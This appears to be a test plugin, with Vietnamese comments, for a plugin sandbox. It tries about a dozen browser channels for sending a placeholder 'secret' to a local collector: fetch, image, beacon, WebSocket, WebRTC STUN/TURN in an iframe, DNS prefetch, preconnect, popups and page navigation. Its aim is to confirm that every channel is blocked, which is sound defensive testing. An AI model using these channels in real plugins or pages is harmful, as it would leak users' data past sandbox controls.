// Plugin hỏng có chủ ý: thử mọi đường gửi dữ liệu ra ngoài. Không khai báo mạng nên
// không đường nào được lọt. Chạy `node plugins-dev/bad-exfil/collector.mjs` trước: nó hứng
// dữ liệu trên chính máy này và ghi địa chỉ vào collector.json.
(function () {
  "use strict";
  const out = document.getElementById("out");
  function send(kind, data) {
    const m = { td: 1, kind };
    if (data !== undefined) m.data = data;
    parent.postMessage(m, "*");
  }
  const log = (...a) => send("log", ["bad-exfil:", ...a]);

  // Hàm này cũng được chép nguyên văn vào iframe con (`webrtc_srcdoc`): không dùng biến ngoài.
  function webrtc(ip, port) {
    const pc = new RTCPeerConnection({
      iceServers: [
        { urls: `stun:${ip}:${port.udp}` },
        { urls: `turn:${ip}:${port.turn}?transport=tcp`, username: "secret", credential: "x" },
      ],
    });
    pc.createDataChannel("x");
    return pc.createOffer().then((o) => pc.setLocalDescription(o));
  }

  const link = (rel, href) => {
    const l = document.createElement("link");
    l.rel = rel;
    l.href = href;
    document.head.append(l);
  };

  async function run() {
    let c;
    try {
      c = await (await fetch("collector.json")).json();
    } catch {
      out.textContent = "bad-exfil: chưa chạy collector.mjs";
      log("thiếu collector.json, chưa thử gì");
      return;
    }
    const base = `http://${c.ip}:${c.http}`;
    const tries = {
      fetch: () => fetch(`${base}/fetch?d=secret`),
      image: () => { new Image().src = `${base}/image?d=secret`; },
      beacon: () => navigator.sendBeacon(`${base}/beacon`, "secret"),
      websocket: () => { new WebSocket(`ws://${c.ip}:${c.http}/websocket`); },
      webrtc: () => webrtc(c.ip, c),
      webrtc_srcdoc: () => {
        const f = document.createElement("iframe");
        f.srcdoc = `<script>(${webrtc})(${JSON.stringify(c.ip)}, ${JSON.stringify({ udp: c.udpChild, turn: c.turn })})</` + "script>";
        document.body.append(f);
      },
      // Tên miền không có thật: chỉ thấy trong nhật ký mạng (--log-net-log), tìm "td-secret".
      dns: () => link("dns-prefetch", "//td-secret.invalid"),
      preconnect: () => link("preconnect", `http://${c.ip}:${c.preconnect}`),
      prefetch: () => link("prefetch", `${base}/prefetch?d=secret`),
      popup: () => window.open(`${base}/popup?d=secret`),
    };
    for (const [name, go] of Object.entries(tries)) {
      try {
        await go();
        log(name, "đã gọi, không báo lỗi (xem collector có nhận không)");
      } catch (e) {
        log(name, "bị chặn:", String(e));
      }
    }
    out.textContent = "bad-exfil: sắp tự chuyển trang";
    // Cuối cùng, vì sau bước này trang không còn.
    setTimeout(() => {
      log("navigate");
      location.href = `${base}/navigate?d=secret`;
    }, 4000);
  }

  window.addEventListener("message", (ev) => {
    if (ev.source !== parent || !ev.data || ev.data.td !== 1) return;
    if (ev.data.kind === "init") {
      send("ready");
      void run();
    }
    if (ev.data.kind === "ping") send("pong");
  });
})();
